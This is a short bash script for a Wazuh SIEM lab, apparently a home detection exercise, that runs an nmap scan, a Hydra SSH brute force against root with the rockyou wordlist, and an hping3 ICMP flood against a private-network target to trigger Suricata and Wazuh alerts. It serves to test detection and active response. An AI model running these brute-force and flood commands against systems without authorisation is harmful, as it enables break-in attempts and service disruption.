#!/bin/bash
# =============================================================================
# run-attacks.sh — Wazuh SIEM Lab Attack Simulation
# Execute from Kali Linux against the Suricata-IDS endpoint
# =============================================================================

TARGET="192.168.40.36"
WORDLIST="/usr/share/wordlists/rockyou.txt"

echo "========================================"
echo " Wazuh SIEM Lab — Attack Simulation"
echo " Target: $TARGET"
echo "========================================"
echo ""

# --- Scenario 1: Network Reconnaissance ---
echo "[*] Scenario 1 — Network Reconnaissance (Nmap)"
echo "[*] Monitor in Wazuh: Security Events → rule.groups: suricata"
echo ""
nmap -Pn -T4 --min-rate 200 "$TARGET"
echo ""
echo "[+] Scenario 1 complete. Check Wazuh Dashboard for Suricata alerts."
echo ""
sleep 5

# --- Scenario 2: SSH Brute Force ---
echo "[*] Scenario 2 — SSH Brute Force (Hydra)"
echo "[*] Monitor in Wazuh: Security Events → rule.groups:authentication_failed"
echo "[*] Monitor Active Response: tail -f /var/ossec/logs/active-responses.log"
echo ""

# Extract rockyou if compressed
if [ -f "${WORDLIST}.gz" ] && [ ! -f "$WORDLIST" ]; then
    echo "[*] Extracting rockyou.txt..."
    sudo gunzip "${WORDLIST}.gz"
fi

if [ ! -f "$WORDLIST" ]; then
    echo "[!] Wordlist not found at $WORDLIST. Skipping brute force scenario."
else
    hydra -l root -P "$WORDLIST" "ssh://$TARGET" -t 4
fi

echo ""
echo "[+] Scenario 2 complete. Check Wazuh for brute force alerts and active response log."
echo ""
sleep 5

# --- Scenario 3: Ping Flood ---
echo "[*] Scenario 3 — ICMP Flood (hping3)"
echo "[*] Monitor in Wazuh: Security Events → rule.groups: suricata"
echo ""
sudo hping3 -1 --flood "$TARGET" &
HPING_PID=$!
sleep 10
kill $HPING_PID 2>/dev/null
echo ""
echo "[+] Scenario 3 complete."
echo ""

echo "========================================"
echo " All scenarios complete."
echo " Review results in Wazuh Dashboard."
echo "========================================"
